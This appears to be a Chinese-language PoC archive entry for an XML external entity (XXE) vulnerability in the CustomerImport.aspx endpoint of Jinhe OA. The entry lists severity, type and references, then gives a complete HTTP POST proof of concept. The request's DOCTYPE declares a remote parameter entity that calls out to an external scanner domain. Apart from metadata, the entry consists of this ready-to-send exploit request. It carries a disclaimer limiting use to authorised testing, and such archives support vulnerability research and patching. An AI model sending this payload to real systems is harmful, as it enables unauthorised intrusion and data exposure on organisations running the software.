---
title: 金和OA CustomerImport.aspx XXE漏洞
cve: ''
severity: 高危
type: XML 外部实体注入
vendor: 金和
product: 金和OA
published: '2025-12-19'
poc: Public
language: http
source: https://vip.vulbox.com/detail/2001936489952448512
biupoc_url: https://poc.biu.life/ti/nW6L6o22N4g_d_Tl8B43xv1ACUywsmjV3VYNs_3d5Lk0APcu4iI6unGdNdPaxRKiVhZRnLqpxXJCbMJVlK6S
references:
- https://mrxn.net/jswz/jhsoft-ContractManagement-CustomerImport-xxe.html
- https://www.ddpoc.com/DVB-2025-10441.html
- https://mrxn.net/tag/XXE
- https://mrxn.net/jswz/page/7
---

# 金和OA CustomerImport.aspx XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nW6L6o22N4g_d_Tl8B43xv1ACUywsmjV3VYNs_3d5Lk0APcu4iI6unGdNdPaxRKiVhZRnLqpxXJCbMJVlK6S) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML 外部实体注入
- **影响产品**：金和OA
- **收录日期**：2025-12-19
- **PoC 状态**：Public

## 描述

金和OA CustomerImport.aspx XXE漏洞

## PoC

```http
POST /c6/JHSoft.Web.ContractManagement/Importing/CustomerImport.aspx/ HTTP/1.1
Host: 
Content-Type: application/xml
Content-Length: 136
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.2779.66 Safari/537.36
Connection: close
Accept-Encoding: gzip

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY % remote SYSTEM "http://SaA0NB.scanner.ylkqzvg.sbs">
%remote;]>
<root/>
```

独立文件：[`pocs/2025/2025_金和oa-customerimport-aspx-xxe漏洞.http`](../../pocs/2025/2025_金和oa-customerimport-aspx-xxe漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/2001936489952448512
- https://mrxn.net/jswz/jhsoft-ContractManagement-CustomerImport-xxe.html
- https://www.ddpoc.com/DVB-2025-10441.html
- https://mrxn.net/tag/XXE
- https://mrxn.net/jswz/page/7
